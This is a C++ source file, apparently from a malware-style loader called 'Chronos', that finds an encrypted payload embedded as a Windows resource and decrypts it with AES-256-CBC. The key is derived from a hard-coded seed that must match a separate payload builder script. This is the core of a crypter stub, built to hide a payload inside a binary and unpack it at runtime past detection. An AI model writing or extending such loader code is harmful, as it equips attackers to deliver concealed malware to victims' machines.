#include "payload_decrypt.hpp"
#include "../crypto/aes.hpp"
#include "../../resources/resource.h"

// Fixed key derivation: SHA-256("ChronosPayloadKey_v1_6767")
// Must match payload_builder/encrypt.py
static const char CHRONOS_KEY_SEED[] = "ChronosPayloadKey_v1_6767";

std::vector<uint8_t> PayloadDecrypt::derive_key() {
    uint8_t hash[32];
    sha256(reinterpret_cast<const uint8_t*>(CHRONOS_KEY_SEED),
           sizeof(CHRONOS_KEY_SEED) - 1, hash);
    return std::vector<uint8_t>(hash, hash + 32);
}

std::vector<uint8_t> PayloadDecrypt::decrypt_resource() {
    HRSRC res = FindResource(nullptr, MAKEINTRESOURCE(IDR_PAYLOAD_BIN), RT_RCDATA);
    if (!res) return {};

    HGLOBAL loaded = LoadResource(nullptr, res);
    if (!loaded) return {};

    DWORD size = SizeofResource(nullptr, res);
    auto data = static_cast<const uint8_t*>(LockResource(loaded));
    if (!data || size < 20) return {};

    uint32_t payload_size = *reinterpret_cast<const uint32_t*>(data);
    const uint8_t* iv = data + 4;
    const uint8_t* ciphertext = data + 20;
    size_t cipher_len = size - 20;

    if (cipher_len == 0 || cipher_len % 16 != 0) return {};

    auto key = derive_key();
    if (key.size() != 32) return {};

    AES256 aes(key.data());
    std::vector<uint8_t> plaintext(cipher_len);
    aes.decrypt_cbc(iv, ciphertext, cipher_len, plaintext.data());

    if (payload_size < cipher_len) {
        plaintext.resize(payload_size);
    }

    SecureZeroMemory(key.data(), key.size());
    return plaintext;
}
